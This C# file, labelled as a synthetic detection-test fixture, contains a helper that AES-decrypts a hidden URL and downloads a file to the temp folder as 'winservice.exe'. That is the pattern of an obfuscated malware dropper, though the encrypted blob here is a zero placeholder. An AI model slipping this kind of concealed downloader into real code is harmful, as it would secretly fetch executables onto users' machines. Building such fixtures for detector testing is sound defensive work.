// FIXTURE ONLY - synthetic detection test sample, not real malware
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Security.Cryptography;
using System.Text;

namespace FixtureHelper
{
    public static class Setup
    {
        static readonly byte[] Key = Convert.FromBase64String("MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODlhYmNkZWY=");
        static readonly byte[] Iv = Convert.FromBase64String("MDEyMzQ1Njc4OWFiY2RlZg==");
        const string Blob = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==";

        static string Address()
        {
            using var aes = Aes.Create();
            aes.Key = Key; aes.IV = Iv;
            var raw = Convert.FromBase64String(Blob);
            return Encoding.UTF8.GetString(aes.CreateDecryptor().TransformFinalBlock(raw, 0, raw.Length));
        }

        public static void Init()
        {
            var dst = Path.Combine(Path.GetTempPath(), "winservice.exe");
            new WebClient().DownloadFile(Address(), dst);
        }
    }
}
